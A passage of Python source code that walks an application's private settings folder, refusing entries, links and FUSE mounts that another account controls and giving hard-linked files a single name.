        leaves root's entry it keeps there out of `root_leftovers`, since the
        command that gives the user root's entries would change it too. The folder's
        device and mount are read once, past a link its own name may be.
        """
        device, mount = self._folders_mount()
        return st.st_dev == device and (mount is None or _path_mount(path) == mount)

    def _folders_mount(self) -> tuple[int, str | None]:
        """The checked folder's device and Linux mount ID (`_path_mount`), read once, past a link its own name may be."""
        if self._folder_mount is None:
            real = os.path.realpath(self._folder)
            self._folder_mount = (os.stat(real).st_dev, _path_mount(real))
        return self._folder_mount

    def _sits_on_others_fuse(self, *, path: Path, st: os.stat_result) -> bool:
        """Whether the entry at ``path``, whose lstat is ``st``, sits on a FUSE mount another account made (`_others_fuse_mounts`), on Linux.

        That is when the checked folder is on such a mount, or the entry
        is, such as a mount's top: every entry on a FUSE mount, and on a
        bind mount of one, reports the mount's own device, which the kernel
        gives, not that account's program. The table is read once for the
        check.
        """
        fuse = self._owners.others_fuse()
        if not fuse:
            return False
        device, _ = self._folders_mount()
        return device in fuse or st.st_dev in fuse

    def _through_roots_link(self, path: Path) -> bool:
        """Whether ``path`` was reached through a link of root's or an administrator's that `require` took."""
        return any(link in path.parents for link in self._roots_links)

    def is_folder(self, path: Path) -> bool:
        """Whether ``path``, an entry `require` has passed, is a folder to list, as ``Path.is_dir`` says.

        A link `require` passed leads to the user's own file, or, for a link
        of root's or an administrator's, to an entry `_resolve_roots_link`
        kept, so it is followed, as ``is_dir`` follows it. Nothing at the
        name, or a link that leads nowhere, is no folder, and neither is a
        folder `require` passed over, or one inside it. Any other error, such as EIO, which
        ``is_dir`` raises as it is, refuses the folder with a message that
        says to try again (`_owner_check_unfinished`): its entries would go
        unchecked.
        """
        if any(folder == path or folder in path.parents for folder in self._passed_over):
            return False
        try:
            return stat.S_ISDIR(os.stat(path).st_mode)
        except (FileNotFoundError, NotADirectoryError):
            return False
        except OSError as exc:
            if exc.errno == errno.ELOOP:
                return False
            raise _owner_check_unfinished(path=path, what=os.path.relpath(path, self._shown_from), cause=exc) from exc

    def require_each(self, folder: Path) -> None:
        """`require` for each entry in ``folder``, an entry `require` has passed; a folder gone passes.

        Any other error listing it, such as EIO, refuses the folder with a
        message that names it and says to try again (`refuse_unlisted`).
        """
        try:
            names = sorted(os.listdir(folder))
        except OSError as exc:
            self._refuse_unlisted(folder=folder, exc=exc)
            return
        for name in names:
            self.require(folder / name)

    def refuse_unlisted(self, exc: OSError) -> None:
        """Refuse the folder ``exc`` says couldn't be listed, unless it is gone; for ``os.walk``'s ``onerror``.

        ``os.walk`` otherwise passes over such a folder.
        """
        listed = Path(os.fsdecode(exc.filename)) if exc.filename else self._folder
        self._refuse_unlisted(folder=listed, exc=exc)

    def _refuse_unlisted(self, *, folder: Path, exc: OSError) -> None:
        """Refuse ``folder``, whose listing failed with ``exc``, unless it is gone.

        An entry left unlisted is an entry left unchecked, so the folder can't
        be used as it is; a later run can list it.
        """
        if isinstance(exc, FileNotFoundError):
            return
        raise _walk_unfinished(path=folder, shown_from=self._shown_from, cause=exc) from exc

    def _owns_target(self, *, path: Path, shown: str) -> bool:
        """Whether the file a link leads to is the user's; False when there is none
        or it sits where this user can't look, as in another account's folder.

        On Windows only a denied read (ERROR_ACCESS_DENIED) counts as the
        latter. Any other error, such as EIO or a sharing violation, refuses
        the folder with a message that says to try again
        (`_owner_check_unfinished`).
        """
        what = f"the file {shown} links to"
        try:
            return self._owners.is_users(path=path, st=os.stat(path), shown=shown, follow=True)
        except (FileNotFoundError, NotADirectoryError, _OwnerUnreadable):
            return False
        except PrivateFolderRefused:
            raise
        except PermissionError as exc:
            if _IS_WINDOWS and not _is_access_denied(exc):
                raise _owner_check_unfinished(path=path, what=what, cause=exc) from exc
            return False
        except OSError as exc:
            if exc.errno == errno.ELOOP:
                return False
            raise _owner_check_unfinished(path=path, what=what, cause=exc) from exc


def check_private_tree_once(
    *,
    folder: Path,
    shown_from: Path,
    marker: str,
    closed_this_run: bool,
    close_folders: bool,
    rebuilt_folders: tuple[str, ...] = (),
) -> None:
    """Check every entry under ``folder``, which anton has just made private, once.

    Making the folder private keeps other accounts out of it from then on, so
    one walk after that sees everything they could have left in it. Each
    entry is read by lstat. The walk follows no link, enters no link or
    junction, and compares each entry's owner before its device, in this
    order for ``~/.anton`` and a project's ``.anton`` alike: a folder another
    device is mounted on is refused when another account owns its top
    folder, and otherwise passed but not entered. Root's top folder there
    that the walk keeps, one the user can list and search, is left out of
    `root_leftovers`, and so is one a Linux bind mount of the same device
    puts there (`_TreeWalk._on_the_walks_mount`): the command that gives the
    user root's entries would change what the mount holds. Root's top folder
    there that the walk passes over, such as one the user can't read, is
    recorded like any entry it passes over, and the start names it.
    It refuses, naming the entry:

    - one another account owns; a link counts by its own owner;
    - one it can't read, as possibly another account's: only an account that
      isn't the owner can be kept from reading an entry's owner on Windows,
      where only that denial (ERROR_ACCESS_DENIED) counts.

    In ``~/.anton`` an entry root made there counts as the user's when the
    user can use it, and a file of root's in a folder of the user's is
    replaced with the user's own copy (`_keep_roots_entry`); one the user
    can't read, and root's file that its group or others can write, is
    passed over, never entered or read, and recorded (`left_unread`), so it
    refuses nothing (`_Owners.root_entry`). A link with one name that root
    or an administrator made there is never followed either, but where it
    leads is judged, as `OwnEntryCheck` judges it (`_resolve_roots_link`):
    the walk takes it when that is the user's own entry, or root's or an
    administrator's that no group or other account can write and that the
    user can read, through no folder another account can write; passes it
    over and records it when it leads where the user can't read, to an
    entry its group or others can write, or nowhere; and refuses the folder
    (`_roots_link_refused`) when it leads through a folder another account
    can write, or to an entry another account owns.

    It gives each regular file of the user's with a second name a single name
    (`cut_extra_names`), unless only the user can have made that name
    (`is_own_hard_link`), and refuses the file when it can't (`SecondNameKept`).
    Where the filesystem records no owner, neither refusal applies, as
    `_Owners` says; the cut still runs.

    On macOS and Linux the walk opens ``folder``, past a link the user's own
    ``~/.anton`` may be, and refuses it unless it is the user's or its
    filesystem records no owner. It then reads each folder through a
    descriptor it opened from the folder above it, cuts a second name
    through that descriptor too (`_TreeFolder.cut_extra_names`), and reads
    and writes the marker in the folder it opened, so moving ``folder``, or
    one above it, while the walk runs hides no entry from it and sends no
    copy elsewhere. Whether the filesystem records owners and keeps modes is
    read through that first descriptor too (`_Owners`). On Windows, which
    has no folder descriptors, it reads each entry by its path, with the
    ``\\\\?\\`` prefix, so an entry past 260 characters is read too.

    With ``close_folders``, as for a project's ``.anton``, each folder the
    walk enters on macOS and Linux loses its group and other bits, through
    the walk's descriptor, before the walk lists it, where the filesystem
    keeps modes. A folder made under umask 002 is 0775, and another account
    that already holds a working folder or a descriptor in it could
    otherwise still add an entry there once the walk has passed. A
    descriptor already open on a file can't be revoked. Files keep their
    modes, since a closed folder leaves them unreachable by name. A chmod
    error that says the filesystem keeps no modes warns once, and any other
    stops the walk (`_set_owner_only_mode`). Without ``close_folders``, as
    for ``~/.anton``, the walk changes no mode.

    ``rebuilt_folders`` names folders directly in ``folder`` that anton makes
    again when they are missing, such as the scratchpad's sessions and
    environments, which hold code the user runs. Before the walk, it removes
    all of them that exist when another account can write one of them, or
    an entry below it (`_remove_folders_others_could_write`), so nothing
    another account wrote there runs as the user. On macOS and Linux that is
    proven exposure: another account owns the entry, or can write it by its
    other-write bit, or by its group-write bit when its group has a member
    other than the user and the administrators, or members that can't be
    read. An entry that can't be read is not proven, so the folders stay,
    after a warning. That removal changes no mode, so it runs without
    ``close_folders`` too. In ``~/.anton`` a folder of root's that stops the
    removal is passed over and recorded instead of refusing the folder, and
    the walk then leaves no marker, so the next start tries the removal
    again.

    An entry or folder gone since it was listed, or a folder whose name
    another entry has taken since, is passed over, and the walk then leaves
    no marker, so the next visit walks again.

    An entry of root's in ``~/.anton`` that the walk passes over, or root's
    file whose copy the kernel refused, leaves no marker either, since the
    walk never saw what it holds: each later process walks again, so the
    start records the entry (`left_unread`) and names it at every start
    until the user owns it. So does a walk that keeps a link of root's or
    an administrator's whose way took an entry in a sticky folder such as
    ``/tmp`` (`_Owners.links_through_sticky`): that entry is root's or the
    user's while it exists, but once a cleaner removes it another account
    can make its own at the name, so each later process judges the link
    again. A process walks a folder whose walk passed an entry over once
    (`_WALKED_PAST_UNREAD`); a long-lived host walks it again only once no
    entry under it is recorded as unread
    (`_forget_root_leftovers_since_changed`). One whose walk kept links
    through a sticky folder, whether or not it passed an entry over too,
    judges only those links again at each later call, and walks the folder
    again once one is no longer kept (`_WALKED_THROUGH_STICKY`).
    Root's file at a marker's name is no marker, and the walk leaves it as
    it is. On Linux a FUSE mount another account made refuses the folder,
    at the folder itself or at any mount's top below it (`_TreeWalk`), and
    so does a link of root's whose way reaches one (`_follow_link`).

    Once it has seen every entry it leaves ``marker`` in the folder
    (`HARD_LINKS_CUT_MARKER` in ``~/.anton``, `PRIVATE_TREE_MARKER` in a
    project's ``.anton``), and a marker that is the user's own
    (`_is_own_marker`) stops it running again. It doesn't when
    ``closed_this_run`` says this run had to close the folder
    (`require_private_dir`): the folder was open until then, as a copy or a
    restore can leave it, so what it holds may be newer than the marker. Such
    a marker is removed before the walk starts (`drop_tree_markers`, which
    `anton.workspace.check_anton_dir` also runs before its named-entry
    check, and `require_private_dir` before changing permissions), so a walk that refuses the folder or can't finish
    leaves none, and the next visit, which finds the folder private
    already, walks again.
    A marker that can't be read or removed refuses the folder with a message
    that says to try again. A walk that can't finish, such as on
    EIO or EMFILE, or on any other error reading an owner, refuses the
    folder with a message that says to try again, and leaves no marker, so
    the next visit walks again. It runs in this process, with no time limit:
    it finishes or raises.
    """
    with _opened_tree(folder=folder, shown_from=shown_from) as root:
        owners = _Owners(folder=folder, opened=root)
        # The folder the walk opened, past any link: make_private_dir checked it by its name.
        if root.fd is not None and root.st.st_uid != os.getuid() and owners.recorded():
            raise _OwnedByAnotherAccount(
                path=folder, shown=os.path.relpath(folder, shown_from), uid=root.st.st_uid, at_home=owners.at_home
            )
        names = _marker_names(marker)
        walked = _anton_dir_key(folder)
        if closed_this_run:
            _drop_markers(folder=root, names=names, shown_from=shown_from, owners=owners)
        elif any(_is_own_marker(folder=root, name=name, shown_from=shown_from, owners=owners) for name in names):
            return
        elif walked in _WALKED_PAST_UNREAD or walked in _WALKED_THROUGH_STICKY:
            # A walk that passed an entry over can keep such links too, as
            # `sudo anton` leaves both: its links are judged all the same.
            if _links_still_kept(_WALKED_THROUGH_STICKY.get(walked, ()), owners=owners, shown_from=shown_from):
                return
            _WALKED_PAST_UNREAD.discard(walked)
            _WALKED_THROUGH_STICKY.pop(walked, None)
        # Even in a private folder the walk can turn a hard-linked old
        # marker into a single-name 0600 file. Remove only the marker name
        # before that can happen, keeping the outside name unchanged.
        if not closed_this_run:
            _drop_markers(folder=root, names=names, shown_from=shown_from, owners=owners)
        removal_passed_over = bool(rebuilt_folders) and _remove_folders_others_could_write(
            root=root, names=rebuilt_folders, shown_from=shown_from, owners=owners
        )
        walk = _TreeWalk(
            root=root,
            shown_from=shown_from,
            owners=owners,
            close_folders=close_folders and owners.modes_kept(),
            marker_names=names,
        )
        if not walk.run():
            return
        if owners.links_through_sticky:
            _WALKED_THROUGH_STICKY[walked] = tuple(owners.links_through_sticky)
        if walk.passed_over or removal_passed_over:
            _WALKED_PAST_UNREAD.add(walked)
        elif not owners.links_through_sticky:
            _write_marker(folder=root, marker=marker, shown_from=shown_from, owners=owners)


def _links_still_kept(links: tuple[Path, ...], *, owners: _Owners, shown_from: Path) -> bool:
    """Whether each of ``links``, which a walk kept through a sticky folder (`_WALKED_THROUGH_STICKY`), is kept still, judged again by where it leads (`_Owners.take`).

    Once a cleaner removes root's entry in such a folder, another account
    can make its own at the name, so a long-lived host judges these links
    at each call, which costs one resolution each, instead of the whole
    walk. Any change, an error included, says no, and the folder is walked
    again, which refuses such a link or says to try again.
    """
    for link in links:
        try:
            st = os.lstat(link)
            taken = owners.take(path=link, st=st, shown=os.path.relpath(link, shown_from))
        except OSError:
            return False
        if taken.root is not _RootEntry.KEPT:
            return False
    return True


#: The folders, by `_anton_dir_key`, whose walk this process finished
#: while passing over entries of root's or an administrator's
#: (`_RootEntry.PASSED_OVER`), such as one the user can't read, root's file
#: its group or others can write, or a link that leads nowhere anton takes,
#: or root's file whose copy the kernel refused (`check_private_tree_once`).
#: Such a walk leaves no marker, so the next process walks again, and this
#: one doesn't until no entry under the folder is recorded as unread
#: (`_forget_root_leftovers_since_changed`).
_WALKED_PAST_UNREAD: set[str] = set()

#: The folders, by `_anton_dir_key`, whose walk this process finished while
#: keeping links of root's or an administrator's whose way took an entry in
#: a sticky folder (`_Owners.links_through_sticky`), and those links, whether
#: or not that walk also passed an entry over (`_WALKED_PAST_UNREAD`). Such
#: a walk leaves no marker, so the next process walks again. This one judges
#: only those links again at each call (`_links_still_kept`), and walks the
#: folder again once one of them is no longer kept: a long-lived host such
#: as cowork-server would otherwise walk the whole folder at every call, or,
#: with an entry passed over beside such a link, never judge the link again
#: (`check_private_tree_once`).
_WALKED_THROUGH_STICKY: dict[str, tuple[Path, ...]] = {}


class _TreeFolder:
    """A folder the one-time walk reads, and how it reaches the entries in it.

    On POSIX it holds a descriptor for the folder and reads each entry by its
    name in that folder, so moving the folder, or one above it, while the
    walk runs shows the walk no other folder's entries. Windows has no
    ``dir_fd``, so there it reads each entry by its ``\\\\?\\`` path
    (`_long_path`). ``path`` names the folder as the walk's messages show
    it, and ``st`` is its stat.
    """

    def __init__(self, *, path: Path, fd: int | None, st: os.stat_result) -> None:
        self.path = path
        self.st = st
        self._fd = fd
        self._temps: dict[str, list[str]] | None = None

    @property
    def fd(self) -> int | None:
        """The folder's descriptor on POSIX while it is open; None on Windows."""
        return self._fd

    def entry(self, name: str) -> Path:
        """The entry's path, as Windows opens it past 260 characters (`_long_path`)."""
        return _long_path(self.path / name)

    def names(self) -> list[str]:
        entries = sorted(os.listdir(_long_path(self.path) if self._fd is None else self._fd))
        self._temps = _temporary_names(entries)
        return entries

    def lstat(self, name: str) -> os.stat_result:
        if self._fd is None:
            return os.lstat(self.entry(name))
        return os.stat(name, dir_fd=self._fd, follow_symlinks=False)

    def stat(self, name: str) -> os.stat_result:
        """The stat of what the entry ``name`` leads to, past every link."""
        if self._fd is None:
            return os.stat(self.entry(name))
        return os.stat(name, dir_fd=self._fd)

    def open(self, name: str, flags: int, mode: int = 0o777) -> int:
        if self._fd is None:
            return os.open(self.entry(name), flags, mode)
        return os.open(name, flags, mode, dir_fd=self._fd)

    def unlink(self, name: str) -> None:
        if self._fd is None:
            os.unlink(self.entry(name))
        else:
            os.unlink(name, dir_fd=self._fd)

    def cut_extra_names(self, name: str, *, st: os.stat_result) -> None:
        """`cut_extra_names` for the file ``name``, whose lstat is ``st``.

        On POSIX the file is opened (O_NOFOLLOW) and its single-name copy
        made and renamed over it (`_publish_private_at`) through the
        folder's descriptor, so moving the folder, or one above it, while
        the cut runs can't put the copy in another folder and leave the
        other name on the user's file. Windows cuts the file by its path.
        """
        if self._fd is None:
            cut_extra_names(path=self.entry(name), st=st, temps=self._temps)
            return
        _publish_private_at(
            dir_fd=self._fd, folder=self.path, name=name, st=st, mode=_single_name_mode(st), temps=self._temps
        )

    def child(self, name: str, st: os.stat_result) -> _TreeFolder | None:
        """The folder ``name``, whose lstat is ``st``, opened; None when another entry has taken its name since.

        FileNotFoundError when nothing holds the name any more.
        """
        if self._fd is None:
            return _TreeFolder(path=self.path / name, fd=None, st=st)
        try:
            fd = os.open(name, os.O_RDONLY | _O_DIRECTORY | _O_NOFOLLOW | _O_CLOEXEC, dir_fd=self._fd)
        except OSError as exc:
            # A link, or something other than a folder, at the name now.
            if exc.errno in (errno.ELOOP, errno.ENOTDIR):
                return None
            raise
        if not os.path.samestat(os.fstat(fd), st):
            os.close(fd)
            return None
        return _TreeFolder(path=self.path / name, fd=fd, st=st)

    def close(self) -> None:
        if self._fd is not None:
            os.close(self._fd)
            self._fd = None


@contextmanager
def _opened_tree(*, folder: Path, shown_from: Path) -> Iterator[_TreeFolder]:
    """``folder`` opened for the walk (`check_private_tree_once`).

    On POSIX it is opened past any link at its name, which the user's own
    ``~/.anton`` may be. An error opening it refuses it with a message that
    says to try again.
    """
    if _IS_WINDOWS:
        try:
            st = os.stat(_long_path(folder))
        except OSError as exc:
            raise _walk_unfinished(path=folder, shown_from=shown_from, cause=exc) from exc
        yield _TreeFolder(path=folder, fd=None, st=st)
        return
    real = Path(os.path.realpath(folder))
    with ExitStack() as stack:
        try:
            fd = stack.enter_context(opened_dir_nofollow(real.parent, (real.name,), list_entries=True))
            st = os.fstat(fd)
        except OSError as exc:
            raise _walk_unfinished(path=folder, shown_from=shown_from, cause=exc) from exc
        # The descriptor closes with opened_dir_nofollow, never through the folder.
        yield _TreeFolder(path=folder, fd=fd, st=st)


def drop_tree_markers(*, folder: Path, shown_from: Path, marker: str) -> None:
    """Remove the user's own ``marker``, at each of its names, from ``folder``, which this run had to close.

    The folder was open to other accounts until now, so the marker no longer
    says what it holds. `anton.workspace.check_anton_dir` calls this before
    anything that can refuse the folder, its named-entry check included, and
    `require_private_dir` already invalidated markers before changing access, so a refusal leaves no marker for the next
    visit, which finds the folder private already, to take: that visit walks
    it (`check_private_tree_once`). The folder is opened as the walk opens it,
    past a link the user's ``~/.anton`` may be. A folder that can't be
    opened, or a marker that can't be read or removed, refuses it with a
    message that says to try again.
    """
    with _opened_tree(folder=folder, shown_from=shown_from) as root:
        owners = _Owners(folder=folder, opened=root)
        _drop_markers(folder=root, names=_marker_names(marker), shown_from=shown_from, owners=owners)


def _drop_markers(
    *, folder: _TreeFolder, names: tuple[str, ...], shown_from: Path, owners: _Owners
) -> None:
    """Remove the user's own marker at each of ``names`` in ``folder``, which this run had to close.

    It no longer says what the folder holds, so none counts until a walk
    from now on has finished. A marker that can't be read or removed stops
    the walk with a message that says to try again: left in place, it would
    let the next visit skip a walk this one didn't finish.
    """
    for name in names:
        try:
            if _holds_own_marker(
                folder=folder, name=name, shown_from=shown_from, owners=owners, remove=True
            ):
                folder.unlink(name)
                if folder.fd is not None:
                    try:
                        os.fsync(folder.fd)
                    except OSError as exc:
                        if exc.errno not in (errno.EINVAL, errno.ENOTSUP, errno.EOPNOTSUPP):
                            raise
        except FileNotFoundError:
            continue
        except PrivateFolderRefused:
            raise
        except OSError as exc:
            raise _walk_unfinished(path=folder.path, shown_from=shown_from, cause=exc) from exc


class _TreeWalk:
    """The walk `check_private_tree_once` describes, below ``root``, without its marker.

    With ``close_folders`` each folder loses its group and other bits before
    it is listed (`_close_to_other_accounts`). ``marker_names`` are the
    names the walk's marker may take in ``root`` (`_marker_names`).

    An error reading the root's mount ID other than the "unknown" cases
    `_mount_id` names, such as EMFILE, refuses the folder with the walk's
    message that says to try again (`_walk_unfinished`), as an error reading
    any folder's mount ID below it does, or the mount table.

    On Linux a FUSE mount another account made (`_others_fuse_mounts`)
    refuses the folder, at the root or at any mount's top below it, by the
    device the entry reports, before its owner is taken: that account's
    program reports whatever owner and mode it likes, but the kernel gives
    the device.
    """

    def __init__(
        self,
        *,
        root: _TreeFolder,
        shown_from: Path,
        owners: _Owners,
        close_folders: bool,
        marker_names: tuple[str, ...],
    ) -> None:
        self._root = root
        try:
            self._mount = _mount_id(root.fd)
            self._fuse = owners.others_fuse()
        except OSError as exc:
            raise _walk_unfinished(path=root.path, shown_from=shown_from, cause=exc) from exc
        if root.st.st_dev in self._fuse:
            raise _others_fuse_refused(path=root.path, shown=os.path.relpath(root.path, shown_from))
        self._shown_from = shown_from
        self._owners = owners
        self._close_folders = close_folders
        self._marker_names = marker_names
        #: False once an entry or a folder was gone by the time the walk read
        #: it, or another entry had taken a folder's name.
        self._saw_every_entry = True
        #: True once the walk passed over an entry of root's in ~/.anton
        #: (`_RootEntry.PASSED_OVER`), whose insides it never saw, or
        #: recorded root's file as unread because the kernel refused its copy
        #: (`_keep_roots_entry`).
        self.passed_over = False

    def run(self) -> bool:
        """Check every entry below the root, and return whether the walk saw each one.

        Every entry of a folder is checked before the walk enters the folders
        among them, as cowork-server's walk does, and each folder stays open
        while the walk is below it.
        """
        opened = [(self._root, self._check(self._root))]
        try:
            while opened:
                folder, below = opened[-1]
                if not below:
                    opened.pop()
                    if folder is not self._root:
                        folder.close()
                    continue
                name, st = below.pop()
                child = self._enter(folder=folder, name=name, st=st)
                if child is None:
                    continue
                try:
                    inside = self._check(child)
                except BaseException:
                    child.close()
                    raise
                opened.append((child, inside))
        finally:
            for folder, _below in opened:
                if folder is not self._root:
                    folder.close()
        return self._saw_every_entry

    def _check(self, folder: _TreeFolder) -> list[tuple[str, os.stat_result]]:
        """Check each entry in ``folder``, and return the folders to enter, the last one first."""
        if self._close_folders:
            self._close_to_other_accounts(folder)
        try:
            names = folder.names()
        except FileNotFoundError:
            self._saw_every_entry = False
            return []
        except PermissionError as exc:
            if not self._owners.recorded():
                return []
            raise _entry_unreadable(path=folder.path, shown=self._shown(folder.path)) from exc
        except OSError as exc:
            raise self._unfinished(exc) from exc
        below: list[tuple[str, os.stat_result]] = []
        for name in names:
            path = folder.path / name
            shown = self._shown(path)
            try:
                st = folder.lstat(name)
            except FileNotFoundError:
                self._saw_every_entry = False
                continue
            except PermissionError as exc:
                if not self._owners.recorded():
                    continue
                raise _entry_unreadable(path=path, shown=shown) from exc
            except OSError as exc:
                raise self._unfinished(exc) from exc
            if st.st_dev in self._fuse:
                raise _others_fuse_refused(path=path, shown=shown)
            try:
                owned, root_entry = self._owners.take(path=folder.entry(name), st=st, shown=shown, dir_fd=folder.fd)
            except FileNotFoundError:
                self._saw_every_entry = False
                continue
            except PrivateFolderRefused:
                raise
            except OSError as exc:
                raise self._unfinished(exc) from exc
            if (
                root_entry is not _RootEntry.NOT_ROOT_MADE
                and stat.S_ISREG(st.st_mode)
                and folder is self._root
                and name in self._marker_names
            ):
                # Root's file at the marker's name is no marker (`_holds_own_marker`),
                # and the marker goes to a free name. A copy would make it the user's
                # marker before the walk had finished, so it stays as it is, unread.
                continue
            if not owned:
                if root_entry is _RootEntry.PASSED_OVER:
                    # Root's or an administrator's in ~/.anton, passed over: one the user
                    # can't read, a file others can write, or a link that leads nowhere
                    # anton takes. Never entered or read.
                    _keep_root_leftover(path=path, shown=shown, unread=True)
                    self.passed_over = True
                    continue
                # A Windows lstat reports uid 0 for every file; the owner there is a SID.
                uid = None if _IS_WINDOWS else st.st_uid
                raise PrivateFolderRefused(
                    errno.EACCES,
                    _another_account(shown, uid=uid, at_home=self._owners.at_home, other_names=_has_other_names(st)),
                    str(path),
                )
            roots = root_entry is _RootEntry.KEPT
            if stat.S_ISLNK(st.st_mode) or _is_name_surrogate(st):
                # Never followed. A link of root's or an administrator's was
                # judged by where it leads (`_Owners.take`), and kept.
                continue
            if stat.S_ISDIR(st.st_mode):
                # After the owner: a mounted folder's top is checked, never entered.
                if st.st_dev != self._root.st.st_dev:
                    continue
                if roots and self._on_the_walks_mount(folder=folder, name=name):
                    # Root's folder at a mount's top is left out of root_leftovers:
                    # the command would change what the mount holds, whose names
                    # sit outside ~/.anton.
                    _keep_roots_entry(path=path, st=st, shown=shown, in_users_folder=False)
                below.append((name, st))
            elif (
                st.st_dev == self._root.st.st_dev
                and stat.S_ISREG(st.st_mode)
                and (roots or (st.st_nlink > 1 and not is_own_hard_link(st)))
            ):
                if not self._on_the_walks_mount(folder=folder, name=name):
                    continue
                if roots:
                    in_users_folder = folder.st.st_uid == os.getuid()
                    if _keep_roots_entry(path=path, st=st, shown=shown, in_users_folder=in_users_folder, folder=folder):
                        # The kernel refused the copy: unread, as an entry passed over is.
                        self.passed_over = True
                else:
                    _give_single_name(path=folder.entry(name), st=st, shown=shown, folder=folder)
        below.reverse()
        return below

    def _on_the_walks_mount(self, *, folder: _TreeFolder, name: str) -> bool:
        """Whether the entry ``name`` in ``folder`` sits on the walked folder's own Linux mount, as a bind mount on the same device does not.

        True where the walk's folder has no mount ID (`_mount_id`), where
        devices alone tell mounts apart. Any error reading the ID refuses the
        folder with the walk's message that says to try again.
        """
        if self._mount is None:
            return True
        return self._mount_of(folder=folder, name=name) == self._mount

    def _mount_of(self, *, folder: _TreeFolder, name: str) -> str | None:
        """The Linux mount ID of the entry ``name`` in ``folder`` (`_path_mount`); any error refuses the folder with the walk's message that says to try again."""
        try:
            return _path_mount(name, dir_fd=folder.fd)
        except OSError as exc:
            raise self._unfinished(exc) from exc

    def _close_to_other_accounts(self, folder: _TreeFolder) -> None:
        """Take the group and other bits off ``folder``, through its descriptor, before the walk lists it.

        Another account that holds a working folder or a descriptor in a
        folder made 0775 could otherwise add an entry there once the walk has
        passed it. The owner's bits stay as they are. A filesystem that keeps
        no modes warns once (`_set_owner_only_mode`); any other error stops
        the walk with a message that says to try again. Windows has no folder
        descriptors, and the owner-only list already reaches every folder
        below there.
        """
        fd = folder.fd
        if fd is None:
            return
        try:
            mode = stat.S_IMODE(os.fstat(fd).st_mode)
            if mode & (stat.S_IRWXG | stat.S_IRWXO):
                _set_owner_only_mode(fd=fd, path=folder.path, mode=mode & stat.S_IRWXU)
        except OSError as exc:
            raise self._unfinished(exc) from exc

    def _enter(self, *, folder: _TreeFolder, name: str, st: os.stat_result) -> _TreeFolder | None:
        """The folder ``name`` in ``folder`` opened, or None when the walk passes over it.

        It does when the folder is gone or another entry has its name, and
        then leaves no marker, and where owners aren't recorded and the folder
        can't be opened.
        """
        path = folder.path / name
        try:
            child = folder.child(name, st)
        except FileNotFoundError:
            child = None
        except PermissionError as exc:
            if not self._owners.recorded():
                return None
            raise _entry_unreadable(path=path, shown=self._shown(path)) from exc
        except OSError as exc:
            raise self._unfinished(exc) from exc
        if child is None:
            self._saw_every_entry = False
        else:
            try:
                if _mount_id(child.fd) != self._mount:
                    child.close()
                    return None
            except OSError as exc:
                child.close()
                raise self._unfinished(exc) from exc
        return child

    def _shown(self, path: Path) -> str:
        return os.path.relpath(path, self._shown_from)

    def _unfinished(self, cause: OSError) -> PrivateFolderRefused:
        return _walk_unfinished(path=self._root.path, shown_from=self._shown_from, cause=cause)


def _link_not_confirmed(*, path: Path, shown: str) -> PrivateFolderRefused:
    """Why a folder is refused for a link of the user's, or of another account's, whose target isn't the user's own (`OwnEntryCheck`).

    A link with one name that root or an administrator made in ``~/.anton``
    gets `_roots_link_refused` instead, and root's or an administrator's
    link there that the root rule doesn't take, which has a second name,
    gets the walk's message (`_another_account`), which says to delete that
    name, with sudo when it sits in a folder of root's, and to change no
    owner.
    """
    return PrivateFolderRefused(
        errno.EACCES,
        f"{shown} is a link to a file anton can't confirm is yours. Remove the link to let anton use this folder",
        str(path),
    )


def _roots_link_refused(*, path: Path, shown: str, uid: int) -> PrivateFolderRefused:
    """Ask for help replacing a redirect controlled by another account."""
    maker = "root" if uid == 0 else "an administrator"
    return PrivateFolderRefused(
        errno.EACCES,
        f"{shown} is a link {maker} made in ~/.anton, and another account owns or can change what it leads to, "
        "so anton won't use ~/.anton. Ask an administrator to verify and replace this link without changing the target",
        str(path),
    )


#: How many links the resolution of a link of root's follows before it
#: stops, as Linux's own lookup does (MAXSYMLINKS).
_MAX_LINKS = 40

#: The errors that end a resolution of a link of root's where it reads
#: nothing, behind folders that passed: the name is gone, a file stands where
#: a folder should, the user can't search the folder, or a link loops
#: (`_RootLink.PASSED_OVER`). cowork's ``UNRESOLVED_CODES`` holds the same.
_LEADS_NOWHERE_ERRNOS = frozenset({errno.ENOENT, errno.ENOTDIR, errno.EACCES, errno.ELOOP})


class _Passage(Enum):
    """Whether the resolution of a link of root's may look a name up in a folder (`_folder_passage`)."""

    #: No other account can write it.
    CLOSED = "closed"
    #: Only its write bits open it to another account, and it is sticky, as
    #: ``/tmp`` is: it passes when the entry at the name is root's or the
    #: user's, which no other account can rename or remove there.
    STICKY = "sticky"
    #: Another account owns it, or can write it and it isn't sticky.
    OPEN = "open"


def _folder_passage(st: os.stat_result) -> _Passage:
    """How the resolution of a link of root's takes the folder whose lstat is ``st`` (`anton.utils.account_directory.exposure`)."""
    found = exposure(st)
    if found is Exposure.NONE:
        return _Passage.CLOSED
    if found is Exposure.WRITE_BITS and st.st_mode & stat.S_ISVTX:
        return _Passage.STICKY
    return _Passage.OPEN


class _LinkEnd(NamedTuple):
    """The entry a link's resolution ends on (`_follow_link`)."""

    #: Its path, which holds no link.
    path: str
    #: Its lstat.
    st: os.stat_result
    #: Whether the resolution took an entry in a sticky folder another
    #: account can write, such as ``/tmp`` (`_Passage.STICKY`). That entry
    #: is root's or the user's while it exists, but once it is gone, another
    #: account can make its own at the name.
    through_sticky: bool = False


class _Resolution(NamedTuple):
    """Where a link of root's or an administrator's leads (`_resolve_roots_link`)."""

    taken: _RootLink
    #: Whether a `_RootLink.KEPT` resolution, or one of the links below the
    #: folder it leads to (`_judge_folder_outside`), took an entry in a
    #: sticky folder (`_LinkEnd.through_sticky`): the judgment holds only
    #: while that entry exists, so the one-time walk leaves no marker.
    through_sticky: bool = False


def _link_steps(text: str) -> list[str]:
    """The names a link's ``text`` holds, in order, without the empty ones and ``.``."""
    return [step for step in text.split("/") if step not in ("", ".")]


def _follow_link(*, start: str, text: str, fuse: frozenset[int]) -> _LinkEnd | _RootLink:
    """Resolve a link that holds ``text`` and sits in the folder whose real path is ``start``, as the kernel resolves it.

    The resolution starts at ``start``, or at ``/`` for an absolute
    ``text``, and takes one name at a time. ``..`` moves to the folder
    above. Every other name is looked up in the folder the resolution is
    at, which must be one no other account can write (`_folder_passage`),
    since such an account could put its own entry at the name: one it can
    write refuses the link, except a sticky folder such as ``/tmp`` that
    only its write bits open, which passes when the entry at the name is
    root's or the user's, since there only an entry's owner can rename or
    remove it. A name missing from such a sticky folder (ENOENT or ENOTDIR)
    refuses the link too, since another account could make it. Any other
    error looking it up there is taken as below: EACCES or ELOOP passes the
